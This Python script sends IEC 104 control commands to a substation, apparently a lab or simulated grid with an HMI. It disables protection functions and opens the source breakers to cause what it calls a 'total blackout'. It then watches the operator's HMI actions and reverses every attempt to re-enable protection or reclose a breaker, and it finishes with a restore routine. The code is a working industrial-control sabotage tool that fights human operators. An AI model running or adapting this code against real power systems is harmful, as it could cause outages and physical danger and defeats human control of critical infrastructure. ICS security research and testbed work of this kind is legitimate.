#!/usr/bin/env python3
import socket
import struct
import sys
import time

from substation_lib import IEC104Client

PROT = [101, 102, 103, 104, 105]
BRK = [1, 2, 3, 4, 5, 6, 7]
SOURCES = [1, 2]


def _drain(c, t):
    c.sock.settimeout(t)
    s = time.time()
    while time.time() - s < t:
        try:
            r = c.recv_apdu()
        except socket.timeout:
            break
        if r is None:
            break
        if r[0] == "I":
            c._send_s()


def cmd(c, type_id, ioa, state, drain=0.4):
    mask = 0x03 if type_id == 46 else 0x01
    for sel in (True, False):
        q = (0x80 if sel else 0x00) | (state & mask)
        asdu = bytes([type_id, 1, 6, 0]) + struct.pack("<H", c.ca)
        asdu += ioa.to_bytes(3, "little") + bytes([q])
        c._send_i(asdu)
        _drain(c, drain)


def scalar(v):
    for k in ("float", "state", "spi"):
        if k in v:
            return v[k]
    return None


def snapshot(c):
    c.sock.settimeout(1.0)
    s = {}
    for o in c.general_interrogation():
        if o["ioa"] is not None:
            s[o["ioa"]] = scalar(o["value"])
    return s


def main():
    hold = float(sys.argv[1]) if len(sys.argv) > 1 else 30.0
    period = float(sys.argv[2]) if len(sys.argv) > 2 else 0.25

    with IEC104Client() as c:
        base = snapshot(c)
        print("target malicious state: protections OFF + sources 1,2 OPEN (total blackout)\n")

        for p in PROT:
            cmd(c, 45, p, 0)
        for b in SOURCES:
            cmd(c, 46, b, 1)
        print(f"sabotage asserted - polling operator inputs every {period * 1000:.0f} ms.")
        print("fight it from the HMI (re-enable a protection, reclose a source)\n")

        t0 = time.time()
        cycles = overrides = 0
        reads = []
        while time.time() - t0 < hold:
            cstart = time.time()
            st = snapshot(c)
            reads.append(time.time() - cstart)
            cycles += 1
            for p in PROT:
                if st.get(p) != 0:
                    cmd(c, 45, p, 0, drain=0.1)
                    overrides += 1
                    print(f"[{time.time() - t0:6.2f}s] operator re-enabled protection {p} -> re-disabled")
            for b in SOURCES:
                if st.get(b) != "OFF":
                    cmd(c, 46, b, 1, drain=0.1)
                    overrides += 1
                    print(f"[{time.time() - t0:6.2f}s] operator reclosed CB{b} -> re-opened")
            sleep = period - (time.time() - cstart)
            if sleep > 0:
                time.sleep(sleep)

        mean_read = sum(reads) / len(reads) if reads else 0.0
        achieved = (time.time() - t0) / cycles if cycles else 0.0
        print(f"\nheld {hold:.0f}s: {cycles} cycles, {overrides} operator corrections overridden")
        print(f"GI read: mean {mean_read * 1000:.0f} ms  |  achieved poll period: {achieved * 1000:.0f} ms "
              f"(target {period * 1000:.0f} ms)")
        if mean_read > period:
            print("note: the GI read alone exceeds the target - that is the protocol-level floor")

        print("\nrestoring...")
        ok = False
        for _ in range(5):
            st = snapshot(c)
            for b in BRK:
                if st.get(b) != base.get(b):
                    cmd(c, 46, b, 2)
            for p in PROT:
                if st.get(p) != base.get(p):
                    cmd(c, 45, p, 1)
            time.sleep(1.0)
            st = snapshot(c)
            if all(st.get(i) == base.get(i) for i in BRK + PROT):
                ok = True
                break
        print("  restored" if ok else "  NOT fully restored - click RESTORE GRID on the HMI")


if __name__ == "__main__":
    main()
